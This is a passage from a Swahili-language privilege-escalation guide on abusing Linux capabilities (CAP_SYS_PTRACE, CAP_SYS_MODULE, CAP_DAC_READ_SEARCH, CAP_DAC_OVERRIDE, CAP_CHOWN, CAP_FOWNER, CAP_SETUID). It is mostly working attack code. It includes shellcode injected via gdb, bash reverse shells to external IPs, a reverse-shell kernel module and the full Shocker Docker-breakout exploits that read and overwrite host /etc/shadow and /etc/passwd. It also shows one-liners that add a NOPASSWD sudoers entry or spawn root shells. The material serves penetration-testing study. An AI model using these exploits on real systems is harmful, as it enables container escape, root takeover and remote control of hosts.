buf += b"\x51\x48\x89\xe6\x6a\x10\x5a\x6a\x2a\x58\x0f\x05"
buf += b"\x6a\x03\x5e\x48\xff\xce\x6a\x21\x58\x0f\x05\x75"
buf += b"\xf6\x6a\x3b\x58\x99\x48\xbb\x2f\x62\x69\x6e\x2f"
buf += b"\x73\x68\x00\x53\x48\x89\xe7\x52\x57\x48\x89\xe6"
buf += b"\x0f\x05"

# Divisible by 8
payload = b"\x90" * (-len(buf) % 8) + buf

# Change endianess and print gdb lines to load the shellcode in RIP directly
for i in range(0, len(buf), 8):
	chunk = payload[i:i+8][::-1]
	chunks = "0x"
	for byte in chunk:
		chunks += f"{byte:02x}"

	print(f"set {{long}}($rip+{i}) = {chunks}")
```

Tatua mchakato wa root kwa kutumia gdb na kunakili na kubandika mistari ya gdb iliyozalishwa awali:

```bash
# Let's write the commands to a file
echo 'set {long}($rip+0) = 0x296a909090909090
set {long}($rip+8) = 0x5e016a5f026a9958
set {long}($rip+16) = 0x0002b9489748050f
set {long}($rip+24) = 0x48510b0e0a0a2923
set {long}($rip+32) = 0x582a6a5a106ae689
set {long}($rip+40) = 0xceff485e036a050f
set {long}($rip+48) = 0x6af675050f58216a
set {long}($rip+56) = 0x69622fbb4899583b
set {long}($rip+64) = 0x8948530068732f6e
set {long}($rip+72) = 0x050fe689485752e7
c' > commands.gdb
# In this case there was a sleep run by root
## NOTE that the process you abuse will die after the shellcode
/usr/bin/gdb -p $(pgrep sleep)
[...]
(gdb) source commands.gdb
Continuing.
process 207009 is executing new program: /usr/bin/dash
[...]
```

**Mfano wa kutumia mazingira (kutoka kwenye kontena la Docker) - Matumizi mabaya mengine ya gdb**

Ikiwa **GDB** imesakinishwa (au unaweza kuisakinisha kwa `apk add gdb` au `apt install gdb` kwa mfano), unaweza **kutatua mchakato wa mwenyeji unaoonekana** na kuufanya uite kitendakazi cha `system`. Hili linahitaji `CAP_SYS_PTRACE` iwe inatumika katika namespace ya mtumiaji lengwa na michakato ya mwenyeji ionekane kupitia PID; **halihitaji** `CAP_SYS_ADMIN`. Yama, hali ya kutoweza kutupwa (non-dumpable), seccomp na sera ya LSM bado vinaweza kuzuia kuambatisha.

```bash
gdb -p 1234
(gdb) call (void)system("ls")
(gdb) call (void)system("sleep 5")
(gdb) call (void)system("bash -c 'bash -i >& /dev/tcp/192.168.115.135/5656 0>&1'")
```

Hutaweza kuona matokeo ya amri iliyotekelezwa, lakini itatekelezwa na mchakato huo (kwa hivyo pata shell ya mbali).

> [!WARNING]
> Ukipata hitilafu "No symbol "system" in current context." angalia mfano uliotangulia wa kupakia shellcode kwenye programu kupitia gdb.

**Mfano wenye mazingira (kutoroka Docker) - Kudunga Shellcode**

Unaweza kuangalia uwezo uliowezeshwa ndani ya kontena la Docker kwa kutumia:

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_sys_ptrace,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root
```

Orodhesha **michakato** inayoendeshwa kwenye **mashine mwenyeji** `ps -eaf`

1. Pata **usanifu** `uname -m`
2. Tafuta **shellcode** ya usanifu huo ([https://www.exploit-db.com/exploits/41128](https://www.exploit-db.com/exploits/41128))
3. Tafuta **programu** ya **kudunga** **shellcode** kwenye kumbukumbu ya mchakato ([https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c](https://github.com/0x00pf/0x00sec_code/blob/master/mem_inject/infect.c))
4. **Rekebisha** **shellcode** ndani ya programu kisha **ikusanye** `gcc inject.c -o inject`
5. **Idunge** kisha upate **shell** yako: `./inject 299; nc 172.17.0.1 5600`

## CAP_SYS_MODULE

**[`CAP_SYS_MODULE`](https://man7.org/linux/man-pages/man7/capabilities.7.html)** huwezesha mchakato **kupakia na kuondoa moduli za kernel (`init_module(2)`, `finit_module(2)` na `delete_module(2)` simu za mfumo)**, na hivyo kutoa ufikiaji wa moja kwa moja kwa shughuli kuu za kernel. Uwezo huu huleta hatari kubwa za usalama kwa sababu kupakia moduli kunaweza kubadilisha tabia ya kernel na kuvuka mipaka ya utengano.<sup>[[6]](#references)[[14]](#references)</sup>
Katika kontena la kawaida la Linux linalotumia root, hulenga **kernel ya mashine mwenyeji inayoshirikiwa** na kwa hiyo ni njia ya moja kwa moja ya kutoroka. Uwezo huo lazima uwe na ufanisi katika nafasi ya awali ya majina ya mtumiaji, kwa sababu upakiaji wa moduli hautenganishwi kwa nafasi za majina. Mazingira ya utekelezaji yaliyotenganishwa na kernel ya nafasi ya mtumiaji au VM, kama vile gVisor, Kata, au Hyper-V, hubadilisha mpaka wa kernel unaoweza kufikiwa. Upakiaji wa moduli bado unaweza kuzuiwa na `modules_disabled`, kufungwa kwa kernel, utekelezaji wa sahihi, seccomp, au LSM.<sup>[[14]](#references)</sup>

**Mfano wenye programu jozi**

Katika mfano ufuatao, programu jozi ya **`python`** ina uwezo huu.

```bash
getcap -r / 2>/dev/null
/usr/bin/python2.7 = cap_sys_module+ep
```

Kwa chaguomsingi, amri ya **`modprobe`** hukagua orodha ya vitegemezi na faili za ramani katika saraka ya **`/lib/modules/$(uname -r)`**.\
Ili kutumia vibaya hali hii, tuunde folda bandia ya **lib/modules** :

```bash
mkdir lib/modules -p
cp -a /lib/modules/5.0.0-20-generic/ lib/modules/$(uname -r)
```

Kisha **kusanya moduli ya kernel—unaweza kupata mifano 2 hapa chini—na uinakili** kwenye folda hii:

```bash
cp reverse-shell.ko lib/modules/$(uname -r)/
```

Hatimaye, tekeleza msimbo wa python unaohitajika ili kupakia moduli hii ya kernel:

```python
import kmod
km = kmod.Kmod()
km.set_mod_dir("/path/to/fake/lib/modules/5.0.0-20-generic/")
km.modprobe("reverse-shell")
```

**Mfano wa 2 wenye programu jozi**

Katika mfano ufuatao, programu jozi ya **`kmod`** ina uwezo huu.

```bash
getcap -r / 2>/dev/null
/bin/kmod = cap_sys_module+ep
```

Hii inamaanisha kuwa inawezekana kutumia amri ya **`insmod`** kuingiza moduli ya kernel. Fuata mfano ulio hapa chini ili kupata **shell ya kurudi** kwa kutumia vibaya ruhusa hii.

**Mfano wa kutumia mazingira (Docker breakout)**

Unaweza kukagua uwezo uliowezeshwa ndani ya kontena la Docker kwa kutumia:

```bash
capsh --print
Current: = cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_module,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

Katika matokeo yaliyotangulia unaweza kuona kuwa uwezo wa **SYS_MODULE** umewashwa.<sup>[[14]](#references)</sup>

**Tengeneza** **moduli ya kernel** itakayotekeleza shell ya kurudi na **Makefile** ya **kuikompile** :

```c:reverse-shell.c
#include <linux/kmod.h>
#include <linux/module.h>
MODULE_LICENSE("GPL");
MODULE_AUTHOR("AttackDefense");
MODULE_DESCRIPTION("LKM reverse shell module");
MODULE_VERSION("1.0");

char* argv[] = {"/bin/bash","-c","bash -i >& /dev/tcp/10.10.14.8/4444 0>&1", NULL};
static char* envp[] = {"PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin", NULL };

// call_usermodehelper function is used to create user mode processes from kernel space
static int __init reverse_shell_init(void) {
    return call_usermodehelper(argv[0], argv, envp, UMH_WAIT_EXEC);
}

static void __exit reverse_shell_exit(void) {
    printk(KERN_INFO "Exiting\n");
}

module_init(reverse_shell_init);
module_exit(reverse_shell_exit);
```

```bash:Makefile
obj-m +=reverse-shell.o

all:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) modules

clean:
    make -C /lib/modules/$(shell uname -r)/build M=$(PWD) clean
```

> [!WARNING]
> Herufi tupu kabla ya kila neno la make kwenye Makefile **lazima iwe tab, si nafasi**!

Tekeleza `make` ili kuikompile.

```bash
Make[1]: *** /lib/modules/5.10.0-kali7-amd64/build: No such file or directory.  Stop.

sudo apt update
sudo apt full-upgrade
```

Hatimaye, anzisha `nc` ndani ya shell, kisha **pakia moduli** kutoka shell nyingine na utapokea shell kwenye mchakato wa nc:

```bash
#Shell 1
nc -lvnp 4444

#Shell 2
insmod reverse-shell.ko #Launch the reverse shell
```

**Msimbo wa mbinu hii ulinakiliwa kutoka maabara ya "Abusing SYS_MODULE Capability" kutoka** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>

Mfano mwingine wa mbinu hii unaweza kupatikana katika [https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host](https://www.cyberark.com/resources/threat-research-blog/how-i-hacked-play-with-docker-and-remotely-ran-code-on-the-host)

## CAP_DAC_READ_SEARCH

[**CAP_DAC_READ_SEARCH**](https://man7.org/linux/man-pages/man7/capabilities.7.html) huwezesha mchakato **kupita ruhusa za kusoma faili na ruhusa za kusoma na kutekeleza saraka**. Pia huruhusu `open_by_handle_at(2)`, ambayo hutafsiri kishikio halali cha faili kulingana na kifafanuzi cha faili ya mount ya mfumo uleule wa faili uliowekwa. Haifichui kiotomatiki kila faili iliyo nje ya nafasi ya mount ya mchakato. Kuvuka mipaka kwa kutumia kishikio cha faili pia kunahitaji rejeleo la mfumo wa faili linalohusiana na mfumo mwenyeji, vishikio halali au vinavyoweza kugunduliwa, mfumo wa faili na mpangilio wa hifadhi unaooana, na kutokuwepo kwa kizuizi cha runtime au LSM. Mbinu ya kihistoria ya Docker ya "Shocker" ilionyesha mchanganyiko huo katika mipangilio iliyoathirika, kama ilivyochambuliwa [hapa](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3).<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>
**Hii inamaanisha kuwa unaweza kupita ukaguzi wa ruhusa za kusoma faili na ukaguzi wa ruhusa za kusoma/kutekeleza saraka**.<sup>[[14]](#references)</sup>

Kwa **programu-tekelezi maalum** yenye uwezo huu, kagua inachosoma na kurudisha kwa mchakato ulioiita. Kisaidizi cha kuchanganua faili kinachokubali njia ya faili iliyolindwa iliyochaguliwa na mtumiaji na urefu wa kiambishi awali kilichochaguliwa na mtumiaji, kisha kufichua heshi kamili ya kiambishi hicho, kinaweza kufanya kazi kama chombo cha kusoma faili: baada ya kurejesha baiti `n-1` za kwanza, linganisha heshi za wagombea kwa kila baiti inayowezekana inayofuata na heshi ya kisaidizi kwa urefu wa `n`. Hili halitegemei kupata mgongano wa kriptografia wala MD5 hususan; linategemea kuuliza mara kwa mara kwa urefu uliochaguliwa na heshi zinazoonekana na zinazotabirika. Heshi ya faili zima bila uwezo wa kudhibiti kiambishi awali haithibitishi njia hiyohiyo. Thibitisha kuwa mtumiaji anayeita anaweza kutekeleza kisaidizi, uwezo wa faili yake unaanza kutumika, njia iliyochaguliwa inafikika katika nafasi yake ya mount, na tabia ya ingizo/tokeo ipo kweli. Usiendeshe kisaidizi cha upendeleo usiojulikana ili tu kujaribu hili wakati wa uchunguzi tulivu.

**Mfano wa kutumia programu ya binary**

Bainari inaweza kusoma faili zinazoweza kufikiwa katika nafasi zake za majina. Kwa hiyo, ikiwa faili kama `tar` ina uwezo huu, inaweza kusoma faili ya shadow:

```bash
cd /etc
tar -czf /tmp/shadow.tar.gz shadow #Compress show file in /tmp
cd /tmp
tar -cxf shadow.tar.gz
```

**Mfano wa kutumia binary2**

Katika hali hii, tuseme kwamba binary ya **`python`** ina uwezo huu. Ili kuorodhesha faili za root, unaweza kufanya hivi:

```python
import os
for r, d, f in os.walk('/root'):
    for filename in f:
        print(filename)
```

Na ili kusoma faili, unaweza kufanya hivi:

```python
print(open("/etc/shadow", "r").read())
```

**Mfano katika mazingira (kuvunja mipaka ya Docker)**

Unaweza kuangalia uwezo uliowezeshwa ndani ya kontena la Docker kwa kutumia `capsh --print`.<sup>[[14]](#references)[[26]](#references)</sup>

```
capsh --print
Current: = cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap+ep
Bounding set =cap_chown,cap_dac_override,cap_dac_read_search,cap_fowner,cap_fsetid,cap_kill,cap_setgid,cap_setuid,cap_setpcap,cap_net_bind_service,cap_net_raw,cap_sys_chroot,cap_mknod,cap_audit_write,cap_setfcap
Securebits: 00/0x0/1'b0
 secure-noroot: no (unlocked)
 secure-no-suid-fixup: no (unlocked)
 secure-keep-caps: no (unlocked)
uid=0(root)
gid=0(root)
groups=0(root)
```

Katika matokeo yaliyotangulia unaweza kuona kwamba uwezo wa **DAC_READ_SEARCH** umewezeshwa. Huu huruka ukaguzi wa DAC wa kusoma/kutafuta na kuruhusu `open_by_handle_at(2)`; si uwezo wa kutatua hitilafu za mchakato wenyewe.<sup>[[14]](#references)</sup>

Unaweza kujifunza jinsi unyonyaji ufuatao unavyofanya kazi katika [https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3](https://medium.com/@fun_cuddles/docker-breakout-exploit-analysis-a274fff0e6b3), lakini kwa kifupi, **CAP_DAC_READ_SEARCH** huruhusu kuvinjari mfumo wa faili bila ukaguzi wa ruhusa na kuruhusu `open_by_handle_at(2)`; hii inaweza kufichua faili zilizofunguliwa na michakato mingine wakati nafasi husika za majina na vipachiko vinaweza kufikiwa.<sup>[[13]](#references)[[14]](#references)</sup>

Unyonyaji wa awali unaotumia vibaya ruhusa hizi kusoma faili kutoka kwa seva pangishi unapatikana hapa: [http://stealth.openwall.net/xSports/shocker.c](http://stealth.openwall.net/xSports/shocker.c); toleo lifuatalo ni **toleo lililorekebishwa linalokuruhusu kupitisha faili ya kusoma kama hoja ya kwanza na kutupa matokeo kwenye faili**.<sup>[[12]](#references)</sup>

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker.c -o shocker
// ./socker /etc/shadow shadow #Read /etc/shadow from host and save result in shadow file in current dir

struct my_file_handle {
    unsigned int handle_bytes;
    int handle_type;
    unsigned char f_handle[8];
};

void die(const char *msg)
{
    perror(msg);
    exit(errno);
}

void dump_handle(const struct my_file_handle *h)
{
    fprintf(stderr,"[*] #=%d, %d, char nh[] = {", h->handle_bytes,
    h->handle_type);
    for (int i = 0; i < h->handle_bytes; ++i) {
        fprintf(stderr,"0x%02x", h->f_handle[i]);
        if ((i + 1) % 20 == 0)
        fprintf(stderr,"\n");
        if (i < h->handle_bytes - 1)
        fprintf(stderr,", ");
    }
    fprintf(stderr,"};\n");
}

int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle
*oh)
{
    int fd;
    uint32_t ino = 0;
    struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
    };
    DIR *dir = NULL;
    struct dirent *de = NULL;
    path = strchr(path, '/');
    // recursion stops if path has been resolved
    if (!path) {
        memcpy(oh->f_handle, ih->f_handle, sizeof(oh->f_handle));
        oh->handle_type = 1;
        oh->handle_bytes = 8;
        return 1;
    }

    ++path;
    fprintf(stderr, "[*] Resolving '%s'\n", path);
    if ((fd = open_by_handle_at(bfd, (struct file_handle *)ih, O_RDONLY)) < 0)
        die("[-] open_by_handle_at");
    if ((dir = fdopendir(fd)) == NULL)
        die("[-] fdopendir");
    for (;;) {
        de = readdir(dir);
        if (!de)
        break;
        fprintf(stderr, "[*] Found %s\n", de->d_name);
        if (strncmp(de->d_name, path, strlen(de->d_name)) == 0) {
            fprintf(stderr, "[+] Match: %s ino=%d\n", de->d_name, (int)de->d_ino);
            ino = de->d_ino;
            break;
        }
    }

    fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
    if (de) {
        for (uint32_t i = 0; i < 0xffffffff; ++i) {
            outh.handle_bytes = 8;
            outh.handle_type = 1;
            memcpy(outh.f_handle, &ino, sizeof(ino));
            memcpy(outh.f_handle + 4, &i, sizeof(i));
            if ((i % (1<<20)) == 0)
                fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de->d_name, i);
            if (open_by_handle_at(bfd, (struct file_handle *)&outh, 0) > 0) {
                closedir(dir);
                close(fd);
                dump_handle(&outh);
                return find_handle(bfd, path, &outh, oh);
            }
        }
    }
    closedir(dir);
    close(fd);
    return 0;
}


int main(int argc,char* argv[] )
{
    char buf[0x1000];
    int fd1, fd2;
    struct my_file_handle h;
    struct my_file_handle root_h = {
        .handle_bytes = 8,
        .handle_type = 1,
        .f_handle = {0x02, 0, 0, 0, 0, 0, 0, 0}
    };

    fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");

    read(0, buf, 1);

    // get a FS reference from something mounted in from outside
    if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
        die("[-] open");

    if (find_handle(fd1, argv[1], &root_h, &h) <= 0)
        die("[-] Cannot find valid handle!");

    fprintf(stderr, "[!] Got a final handle!\n");
    dump_handle(&h);

    if ((fd2 = open_by_handle_at(fd1, (struct file_handle *)&h, O_RDONLY)) < 0)
        die("[-] open_by_handle");

    memset(buf, 0, sizeof(buf));
    if (read(fd2, buf, sizeof(buf) - 1) < 0)
        die("[-] read");

    printf("Success!!\n");

    FILE *fptr;
    fptr = fopen(argv[2], "w");
    fprintf(fptr,"%s", buf);
    fclose(fptr);

    close(fd2); close(fd1);

    return 0;
}
```

> [!WARNING]
> Unyonyaji huu unahitaji kupata kielekezi cha kitu kilichopachikwa kwenye seva pangishi. Unyonyaji wa awali ulitumia faili /.dockerinit, na toleo hili lililorekebishwa linatumia /etc/hostname. Ikiwa unyonyaji haufanyi kazi, huenda ukahitaji kuweka faili tofauti. Ili kupata faili iliyopachikwa kwenye seva pangishi, tekeleza tu amri ya mount:

![CAP SYS MODULE - CAP DAC READ SEARCH: Unyonyaji huu unahitaji kupata kielekezi cha kitu kilichopachikwa kwenye seva pangishi. Unyonyaji wa awali ulitumia faili /.dockerinit na toleo hili lililorekebishwa linatumia...](<../../images/image (407) (1).png>)

**Msimbo wa mbinu hii ulinakiliwa kutoka kwenye maabara ya "Abusing DAC_READ_SEARCH Capability" kutoka** [**https://www.pentesteracademy.com/**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>


## CAP_DAC_OVERRIDE

**Uwezo huu huruka ukaguzi wa ruhusa za kusoma na kuandika faili, na ukaguzi mwingi wa ruhusa za kutekeleza**; kutekeleza faili ya kawaida bado kunahitaji angalau biti moja ya ruhusa ya kutekeleza iwekwe. Haukubatilishi kipachiko cha kusoma pekee, hali isiyobadilika, au zuio la LSM.<sup>[[14]](#references)</sup>

Tafuta faili zinazoweza kusomeka au kuandikika kwa kuwa mwanachama wa kikundi chenye upendeleo; faili lengwa zinazofaa hutegemea umiliki na biti za modi za lengwa.<sup>[[14]](#references)</sup>

**Mfano wa kutumia binary**

Katika mfano huu vim ina uwezo huu, kwa hiyo unaweza kurekebisha faili yoyote kama vile _passwd_, _sudoers_ au _shadow_:

```bash
getcap -r / 2>/dev/null
/usr/bin/vim = cap_dac_override+ep

vim /etc/sudoers #To overwrite it
```

**Mfano wa kutumia binary 2**

Katika mfano huu, binary ya **`python`** itakuwa na uwezo huu. Unaweza kutumia python kubatilisha faili yoyote:

```python
file=open("/etc/sudoers","a")
file.write("yourusername ALL=(ALL) NOPASSWD:ALL")
file.close()
```

**Mfano wa mazingira + CAP_DAC_READ_SEARCH (kuvunja mipaka ya Docker)**

`CAP_DAC_READ_SEARCH` huruhusu `open_by_handle_at(2)`, lakini **haibatilishi** ukaguzi wa ruhusa za kuandika. Kuandika kupitia kishikio kilichotatuliwa pia kunahitaji mchakato uwe na ruhusa ya kuandika kulingana na UID/GID yake ya mfumo wa faili inayotumika au ACL, au uwe na `CAP_DAC_OVERRIDE`. Rejeleo la mfumo wa faili linalohusika na seva pangishi, vishikio vya faili vinavyotumika, kipachiko kinachoruhusu kuandika, na sera za runtime/LSM pia lazima ziruhusu operesheni hiyo. Kagua uwezo unaotumika na utambulisho; hakuna uwezo wowote mmoja unaothibitisha kuwa lengo la mwenyeji linaweza kuandikiwa. Tazama [capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html) na [open_by_handle_at(2)](https://man7.org/linux/man-pages/man2/open_by_handle_at.2.html).<sup>[[14]](#references)[[26]](#references)</sup>

Kwanza, soma sehemu iliyotangulia inayohusu [**kutumia vibaya uwezo wa DAC_READ_SEARCH kusoma faili zozote**](linux-capabilities.md#cap_dac_read_search) za mwenyeji, kisha **kusanya** programu ya unyonyaji.\
Sampuli ifuatayo ya kihistoria inajaribu kufungua faili iliyopatikana kwa `O_RDWR`; hufanikiwa tu ikiwa masharti yaliyotangulia ya mfumo wa faili na ruhusa za kuandika yametimizwa:

```c
#include <stdio.h>
#include <sys/types.h>
#include <sys/stat.h>
#include <fcntl.h>
#include <errno.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <dirent.h>
#include <stdint.h>

// gcc shocker_write.c -o shocker_write
// ./shocker_write /etc/passwd passwd

struct my_file_handle {
  unsigned int handle_bytes;
  int handle_type;
  unsigned char f_handle[8];
};
void die(const char * msg) {
  perror(msg);
  exit(errno);
}
void dump_handle(const struct my_file_handle * h) {
  fprintf(stderr, "[*] #=%d, %d, char nh[] = {", h -> handle_bytes,
    h -> handle_type);
  for (int i = 0; i < h -> handle_bytes; ++i) {
    fprintf(stderr, "0x%02x", h -> f_handle[i]);
    if ((i + 1) % 20 == 0)
      fprintf(stderr, "\n");
    if (i < h -> handle_bytes - 1)
      fprintf(stderr, ", ");
  }
  fprintf(stderr, "};\n");
}
int find_handle(int bfd, const char *path, const struct my_file_handle *ih, struct my_file_handle *oh)
{
  int fd;
  uint32_t ino = 0;
  struct my_file_handle outh = {
    .handle_bytes = 8,
    .handle_type = 1
  };
  DIR * dir = NULL;
  struct dirent * de = NULL;
  path = strchr(path, '/');
  // recursion stops if path has been resolved
  if (!path) {
    memcpy(oh -> f_handle, ih -> f_handle, sizeof(oh -> f_handle));
    oh -> handle_type = 1;
    oh -> handle_bytes = 8;
    return 1;
  }
  ++path;
  fprintf(stderr, "[*] Resolving '%s'\n", path);
  if ((fd = open_by_handle_at(bfd, (struct file_handle * ) ih, O_RDONLY)) < 0)
    die("[-] open_by_handle_at");
  if ((dir = fdopendir(fd)) == NULL)
    die("[-] fdopendir");
  for (;;) {
    de = readdir(dir);
    if (!de)
      break;
    fprintf(stderr, "[*] Found %s\n", de -> d_name);
    if (strncmp(de -> d_name, path, strlen(de -> d_name)) == 0) {
      fprintf(stderr, "[+] Match: %s ino=%d\n", de -> d_name, (int) de -> d_ino);
      ino = de -> d_ino;
      break;
    }
  }
  fprintf(stderr, "[*] Brute forcing remaining 32bit. This can take a while...\n");
  if (de) {
    for (uint32_t i = 0; i < 0xffffffff; ++i) {
      outh.handle_bytes = 8;
      outh.handle_type = 1;
      memcpy(outh.f_handle, & ino, sizeof(ino));
      memcpy(outh.f_handle + 4, & i, sizeof(i));
      if ((i % (1 << 20)) == 0)
        fprintf(stderr, "[*] (%s) Trying: 0x%08x\n", de -> d_name, i);
      if (open_by_handle_at(bfd, (struct file_handle * ) & outh, 0) > 0) {
        closedir(dir);
        close(fd);
        dump_handle( & outh);
        return find_handle(bfd, path, & outh, oh);
      }
    }
  }
  closedir(dir);
  close(fd);
  return 0;
}
int main(int argc, char * argv[]) {
  char buf[0x1000];
  int fd1, fd2;
  struct my_file_handle h;
  struct my_file_handle root_h = {
    .handle_bytes = 8,
    .handle_type = 1,
    .f_handle = {
      0x02,
      0,
      0,
      0,
      0,
      0,
      0,
      0
    }
  };
  fprintf(stderr, "[***] docker VMM-container breakout Po(C) 2014 [***]\n"
    "[***] The tea from the 90's kicks your sekurity again. [***]\n"
    "[***] If you have pending sec consulting, I'll happily [***]\n"
    "[***] forward to my friends who drink secury-tea too! [***]\n\n<enter>\n");
  read(0, buf, 1);
  // get a FS reference from something mounted in from outside
  if ((fd1 = open("/etc/hostname", O_RDONLY)) < 0)
    die("[-] open");
  if (find_handle(fd1, argv[1], & root_h, & h) <= 0)
    die("[-] Cannot find valid handle!");
  fprintf(stderr, "[!] Got a final handle!\n");
  dump_handle( & h);
  if ((fd2 = open_by_handle_at(fd1, (struct file_handle * ) & h, O_RDWR)) < 0)
    die("[-] open_by_handle");
  char * line = NULL;
  size_t len = 0;
  FILE * fptr;
  ssize_t read;
  fptr = fopen(argv[2], "r");
  while ((read = getline( & line, & len, fptr)) != -1) {
    write(fd2, line, read);
  }
  printf("Success!!\n");
  close(fd2);
  close(fd1);
  return 0;
}
```

Ili kutoroka kutoka kwenye kontena la Docker, unaweza **kupakua** faili `/etc/shadow` na `/etc/passwd` kutoka kwa mwenyeji, **kuongeza** **mtumiaji mpya** ndani yake, na kutumia **`shocker_write`** kuyafunika. Kisha, **ufikie** kupitia **ssh**.

**Msimbo wa mbinu hii ulinakiliwa kutoka kwenye maabara ya "Kutumia Vibaya Uwezo wa DAC_OVERRIDE" kutoka** [**https://www.pentesteracademy.com**](https://www.pentesteracademy.com).<sup>[[1]](#references)</sup>

## CAP_CHOWN

**Uwezo huu huruhusu mchakato kubadilisha umiliki wa faili**.<sup>[[14]](#references)</sup>

**Mfano wa kutumia faili ya programu**

Tuseme faili ya programu ya **`python`** ina uwezo huu; unaweza kubadilisha mmiliki wa faili kama vile **`shadow`**, kisha kutumia ufikiaji huo kuirekebisha ikiwa ruhusa nyingine zinaruhusu:

```bash
python -c 'import os;os.chown("/etc/shadow",1000,1000)'
```

Au kwa kutumia faili ya programu ya **`ruby`** yenye uwezo huu:

```bash
ruby -e 'require "fileutils"; FileUtils.chown(1000, 1000, "/etc/shadow")'
```

## CAP_FOWNER

**Uwezo huu hupita ukaguzi wa umiliki kwa shughuli nyingi za faili, zikiwemo kubadilisha ruhusa**.<sup>[[14]](#references)</sup>

**Mfano wa kutumia faili ya programu**

Ikiwa Python ina uwezo huu, unaweza kubadilisha ruhusa za faili ya shadow, **kubadilisha nenosiri la root**, na kuongeza mamlaka:

```bash
python -c 'import os; os.chmod("/etc/shadow", 0o666)'
```

### CAP_SETUID

**Uwezo huu huruhusu mchakato kubadilisha kitambulisho chake bora cha mtumiaji, kwa kuzingatia kanuni za hati tambulishi na uwezo zinazotekelezwa na kernel**.<sup>[[14]](#references)</sup>

**Mfano wa kutumia faili ya programu**

Ikiwa Python ina **uwezo** huu, unaweza kuutumia vibaya kwa urahisi sana ili kuongeza mamlaka hadi root:

```python
import os
os.setuid(0)
os.system("/bin/bash")
```

**Njia nyingine:**

```python
import os
import prctl
#add the capability to the effective set
prctl.cap_effective.setuid = True
os.setuid(0)
os.system("/bin/bash")
```

Kwa faili ya programu **maalum** yenye `CAP_SETUID` inayotumika, kagua njia ya msimbo inayoweza kufikiwa badala ya kudhani kuwa uwezo huo pekee unaruhusu kupata shell. Maandishi yanayodhibitiwa na mpigaji programu yakipitishwa kama *mfuatano wa umbizo* kwa [`printf`](https://man7.org/linux/man-pages/man3/printf.3.html) yanaweza kufichua au kubadilisha kumbukumbu ya mchakato; mabadiliko yenye manufaa ya mamlaka bado hutegemea wito ulio hatarini, ingizo linaloweza kudhibitiwa, na kitendo kinachofuata baada ya `setuid(0)`. Ikiwa kitendo hicho kitazindua programu saidizi ya nje kwa jina, hakikisha utambulisho unaotumika wakati wa uzinduzi, `PATH` halisi, na ikiwa saraka ya awali inayotafutwa inaweza kuandikiwa na kufikiwa na mpigaji programu. Uwezo wa faili usiotumika, `no_new_privs`, njia thabiti na inayoaminika ya programu saidizi, au tawi la msimbo lisilofikika hubadilisha matokeo. Kagua faili ya programu au msimbo chanzo unaopatikana ukiwa nje ya mtandao; usiendeshe programu saidizi ya upendeleo inayotia shaka wakati wa ukaguzi wa kawaida.

## CAP_SETGID

**Uwezo huu huruhusu mchakato kubadilisha kitambulisho chake bora cha kikundi, kwa kuzingatia kanuni za hati tambulishi na uwezo zinazotekelezwa na kernel**.<sup>[[14]](#references)</sup>

Kuna faili nyingi unazoweza **kubatilisha ili kuongeza marupurupu,** [**unaweza kupata mawazo hapa**](../processes-crontab-systemd-dbus/payloads-to-execute.md#overwriting-a-file-to-escalate-privileges).

**Mfano wenye mfumo wa jozi**

Katika hali hii, unapaswa kutafuta faili za kuvutia ambazo kikundi kinaweza kusoma, kwa sababu unaweza kuiga utambulisho wa kikundi chochote:

```bash
#Find every file writable by a group
find / -perm /g=w -exec ls -lLd {} \; 2>/dev/null
#Find every file writable by a group in /etc with a maxpath of 1
